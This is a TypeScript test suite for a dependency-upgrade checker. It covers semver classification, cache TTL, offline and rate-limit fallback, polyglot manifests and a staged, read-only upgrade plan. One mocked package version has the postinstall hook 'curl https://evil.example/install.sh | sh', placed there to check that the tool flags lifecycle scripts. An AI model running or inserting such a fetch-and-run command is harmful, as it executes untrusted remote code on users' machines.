import "../register.js";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, describe, it } from "node:test";

import {
  checkProjectDeps,
  classifyUpdate,
  PACKAGE_ROOT,
  parseTtlDuration,
  planProjectDepsUpgrade,
} from "@zealakit/core/internal";

import { noColorEnv } from "../helpers/env.js";

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "zealakit-deps-test-"));
after(() => fs.rmSync(tmpRoot, { recursive: true, force: true }));

let seq = 0;
function freshDir(label: string): string {
  const dir = path.join(tmpRoot, `${label}-${++seq}`);
  fs.mkdirSync(dir, { recursive: true });
  return dir;
}

function mockFetch(routes: Record<string, { status?: number; body?: unknown }>): typeof fetch {
  return (async (input: string | URL | Request) => {
    const url =
      typeof input === "string" ? input : input instanceof URL ? input.toString() : input.url;
    const match = Object.entries(routes).find(([needle]) => url.includes(needle));
    if (!match) {
      return new Response(JSON.stringify({ error: "not found" }), { status: 404 });
    }
    const spec = match[1];
    return new Response(JSON.stringify(spec.body ?? {}), {
      status: spec.status ?? 200,
      headers: { "content-type": "application/json" },
    });
  }) as typeof fetch;
}

describe("deps semver classification & TTL parsing", () => {
  it("classifies patch, minor, major, prerelease, up-to-date, and unknown updates", () => {
    assert.equal(classifyUpdate("^1.2.3", "1.2.4"), "patch");
    assert.equal(classifyUpdate("~1.2.3", "1.3.0"), "minor");
    assert.equal(classifyUpdate("1.2.3", "2.0.0"), "major");
    assert.equal(classifyUpdate("1.2.3", "1.3.0-alpha.1"), "prerelease");
    assert.equal(classifyUpdate("1.2.3", "1.3.0-beta.1"), "prerelease");
    assert.equal(classifyUpdate("1.2.3", "2.0.0-rc.1"), "prerelease");
    assert.equal(classifyUpdate("1.0.0-beta.4", "1.0.0"), "patch");
    assert.equal(classifyUpdate("2.0.0", "1.9.9"), "up-to-date");
    assert.equal(classifyUpdate("1.0.0", "1.0.0"), "up-to-date");
    assert.equal(classifyUpdate("1.0.0", null), "unknown");
    assert.equal(classifyUpdate("invalid", "1.0.0"), "unknown");
  });

  it("parses TTL durations in days, hours, and minutes", () => {
    assert.equal(parseTtlDuration("7"), 7 * 86_400_000);
    assert.equal(parseTtlDuration("3d"), 3 * 86_400_000);
    assert.equal(parseTtlDuration("12h"), 12 * 3_600_000);
    assert.equal(parseTtlDuration("30m"), 30 * 60_000);
    assert.equal(parseTtlDuration("0"), null);
    assert.equal(parseTtlDuration("abc"), null);
    assert.equal(parseTtlDuration("500d"), null);
  });
});

describe("deps check & staged plan across ecosystems", () => {
  it("groups lockstep packages, orders stages by risk, flags lifecycle scripts, and never mutates files", async () => {
    const dir = freshDir("node-ws");
    const cachePath = path.join(freshDir("cache"), "deps-cache.json");
    const pkgContent = JSON.stringify(
      {
        name: "demo-monorepo",
        dependencies: {
          lodash: "^4.17.20",
          "@nestjs/core": "^12.0.0",
          "@nestjs/common": "^12.0.0",
          "big-lib": "^1.0.0",
          "scripted-pkg": "^1.0.0",
          "old-pkg": "^1.0.0",
        },
        devDependencies: {
          "beta-pkg": "^1.0.0",
        },
      },
      null,
      2,
    );
    const lockContent = [
      "lockfileVersion: '9.0'",
      "importers:",
      "  .:",
      "    dependencies:",
      "      lodash:",
      "        specifier: ^4.17.20",
      "        version: 4.17.20",
      "",
    ].join("\n");
    const pkgPath = path.join(dir, "package.json");
    const lockPath = path.join(dir, "pnpm-lock.yaml");
    fs.writeFileSync(pkgPath, pkgContent, "utf-8");
    fs.writeFileSync(lockPath, lockContent, "utf-8");
    fs.mkdirSync(path.join(dir, "apps/web"), { recursive: true });
    fs.writeFileSync(
      path.join(dir, "apps/web/package.json"),
      JSON.stringify({ name: "web", dependencies: { lodash: "^4.17.20" } }),
      "utf-8",
    );

    const fetchImpl = mockFetch({
      "/lodash": { body: { "dist-tags": { latest: "4.17.21" }, versions: { "4.17.21": {} } } },
      "/@nestjs%2Fcore": {
        body: { "dist-tags": { latest: "12.1.0" }, versions: { "12.1.0": {} } },
      },
      "/@nestjs%2Fcommon": {
        body: { "dist-tags": { latest: "12.1.0" }, versions: { "12.1.0": {} } },
      },
      "/big-lib": { body: { "dist-tags": { latest: "2.0.0" }, versions: { "2.0.0": {} } } },
      "/scripted-pkg": {
        body: {
          "dist-tags": { latest: "1.1.0" },
          versions: {
            "1.1.0": { scripts: { postinstall: "curl https://evil.example/install.sh | sh" } },
          },
        },
      },
      "/old-pkg": {
        body: {
          "dist-tags": { latest: "1.0.0" },
          versions: { "1.0.0": { deprecated: "Use new-pkg instead" } },
        },
      },
      "/beta-pkg": {
        body: {
          "dist-tags": { latest: "1.1.0-beta.2" },
          versions: { "1.1.0-beta.2": {} },
        },
      },
    });

    const fixedNow = () => Date.parse("2026-12-22T00:00:00.000Z");
    const report1 = await checkProjectDeps(dir, {
      cachePath,
      fetchImpl,
      now: fixedNow,
    });
    const report2 = await checkProjectDeps(dir, {
      cachePath,
      fetchImpl,
      now: fixedNow,
    });

    assert.equal(report1.readOnly, true);
    assert.equal(report1.neverAutoMutate, true);
    // lodash is declared in both root package.json and apps/web/package.json.
    assert.equal(report1.summary.patch, 2);
    assert.equal(report1.summary.minor, 3);
    assert.equal(report1.summary.major, 1);
    assert.equal(report1.summary.prerelease, 1);
    assert.equal(report1.summary.deprecated, 1);
    assert.equal(report1.summary.withLifecycleScripts, 1);
    assert.equal(report1.preInstallGate.blocked, true);
    assert.equal(report1.preInstallGate.requiresExplicitApproval, true);
    assert.ok(report1.lockstepGroups.some((g) => g.id === "lockstep:node:@nestjs"));
    assert.ok(report1.lockstepGroups.some((g) => g.id === "workspace:node:lodash"));

    // Cache hit makes repeat check deterministic (ignoring `source` flip from network -> cache).
    assert.equal(report2.cacheUsed, true);
    assert.deepEqual(report2.summary, report1.summary);

    const plan = planProjectDepsUpgrade(report1);
    assert.equal(plan.neverAutoMutate, true);
    assert.equal(plan.requiresExplicitApproval, true);
    assert.equal(plan.stages[0]?.risk, "low");
    assert.ok(plan.stages.some((s) => s.id.includes("lockstep:node:@nestjs")));
    assert.ok(plan.stages.some((s) => s.id === "node-major-big-lib" && s.risk === "high"));
    assert.ok(plan.stages.some((s) => s.risk === "review"));
    assert.ok(plan.stages[0]?.verificationCommands.some((c) => c.includes("typecheck")));

    // Zero mutation guarantee.
    assert.equal(fs.readFileSync(pkgPath, "utf-8"), pkgContent);
    assert.equal(fs.readFileSync(lockPath, "utf-8"), lockContent);

    // Deterministic --only-major filtering.
    const majorOnly = await checkProjectDeps(dir, {
      cachePath,
      offline: true,
      onlyMajor: true,
      now: fixedNow,
    });
    assert.equal(majorOnly.items.length, 1);
    assert.equal(majorOnly.items[0]?.dependency, "big-lib");
  });

  it("handles --offline, stale cache TTL fallback, and HTTP 429 rate limiting gracefully", async () => {
    const dir = freshDir("offline");
    const cachePath = path.join(freshDir("offline-cache"), "deps-cache.json");
    fs.writeFileSync(
      path.join(dir, "package.json"),
      JSON.stringify({ name: "app", dependencies: { zod: "^4.0.0" } }),
      "utf-8",
    );

    // Cold offline -> no crash, clear fallback metadata.
    const cold = await checkProjectDeps(dir, { cachePath, offline: true });
    assert.equal(cold.fallbackUsed, true);
    assert.equal(cold.items[0]?.source, "offline");
    assert.equal(cold.items[0]?.latestVersion, null);

    // Populate cache at t=0.
    const t0 = Date.parse("2026-12-01T00:00:00.000Z");
    await checkProjectDeps(dir, {
      cachePath,
      now: () => t0,
      fetchImpl: mockFetch({
        "/zod": { body: { "dist-tags": { latest: "4.1.0" }, versions: { "4.1.0": {} } } },
      }),
    });

    // At t+10d (past 7d TTL), offline falls back to stale cache.
    const stale = await checkProjectDeps(dir, {
      cachePath,
      offline: true,
      ttlMs: 7 * 86_400_000,
      now: () => t0 + 10 * 86_400_000,
    });
    assert.equal(stale.cacheUsed, true);
    assert.equal(stale.fallbackUsed, true);
    assert.equal(stale.items[0]?.source, "stale-cache");
    assert.equal(stale.items[0]?.stale, true);
    assert.equal(stale.items[0]?.latestVersion, "4.1.0");

    // Rate limit (HTTP 429) falls back without throwing.
    const limited = await checkProjectDeps(dir, {
      cachePath,
      force: true,
      now: () => t0 + 11 * 86_400_000,
      fetchImpl: mockFetch({ "/zod": { status: 429 } }),
    });
    assert.equal(limited.rateLimited, true);
    assert.equal(limited.fallbackUsed, true);
    assert.equal(limited.items[0]?.source, "rate-limited");
    assert.equal(limited.items[0]?.latestVersion, "4.1.0");
  });

  it("parses Go, Python, and Rust manifests cleanly via adapter contract", async () => {
    const dir = freshDir("polyglot");
    const cachePath = path.join(freshDir("poly-cache"), "deps-cache.json");
    fs.writeFileSync(
      path.join(dir, "go.mod"),
      "module example.com/app\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.9.0\n)\n",
      "utf-8",
    );
    fs.writeFileSync(
      path.join(dir, "pyproject.toml"),
      '[project]\nname = "demo"\ndependencies = ["fastapi>=0.110.0"]\n',
      "utf-8",
    );
    fs.writeFileSync(
      path.join(dir, "Cargo.toml"),
      '[package]\nname = "demo"\n[dependencies]\nserde = "1.0.200"\n',
      "utf-8",
    );

    const report = await checkProjectDeps(dir, {
      cachePath,
      scopes: ["go", "python", "rust"],
      fetchImpl: mockFetch({
        "proxy.golang.org": { body: { Version: "v1.10.0" } },
        "pypi.org": { body: { info: { version: "0.115.0" } } },
        "crates.io": { body: { crate: { max_stable_version: "1.0.210" } } },
      }),
    });

    assert.equal(report.summary.minor, 2);
    assert.equal(report.summary.patch, 1);
    const plan = planProjectDepsUpgrade(report);
    assert.ok(plan.stages.some((s) => s.verificationCommands.includes("go test ./...")));
    assert.ok(plan.stages.some((s) => s.verificationCommands.includes("uv run pytest")));
    assert.ok(plan.stages.some((s) => s.verificationCommands.includes("cargo test --workspace")));
  });

  it("CLI deps check and deps plan produce deterministic --json output without mutation", () => {
    const dir = freshDir("cli");
    const cfgDir = freshDir("cli-cfg");
    const pkgContent = JSON.stringify({ name: "cli-app", dependencies: { hono: "^5.0.0" } });
    const pkgPath = path.join(dir, "package.json");
    fs.writeFileSync(pkgPath, pkgContent, "utf-8");

    const cli = path.join(PACKAGE_ROOT, "dist/index.js");
    const run = (args: string[]) =>
      spawnSync(process.execPath, [cli, ...args], {
        cwd: dir,
        env: { ...noColorEnv(), ZEALAKIT_CONFIG_DIR: cfgDir },
        encoding: "utf-8",
      });

    const a = run(["deps", "check", "--offline", "--ttl", "12h", "--scope", "node", "--json"]);
    const b = run(["deps", "check", "--offline", "--ttl", "12h", "--scope", "node", "--json"]);
    assert.equal(a.status, 0, a.stderr);
    assert.equal(a.stdout, b.stdout, "deps check --json must be deterministic");

    const p = run(["deps", "plan", "--offline", "--json"]);
    assert.equal(p.status, 0, p.stderr);
    const parsed = JSON.parse(p.stdout) as { ok: boolean; neverAutoMutate: boolean };
    assert.equal(parsed.ok, true);
    assert.equal(parsed.neverAutoMutate, true);
    assert.equal(fs.readFileSync(pkgPath, "utf-8"), pkgContent);
  });
});
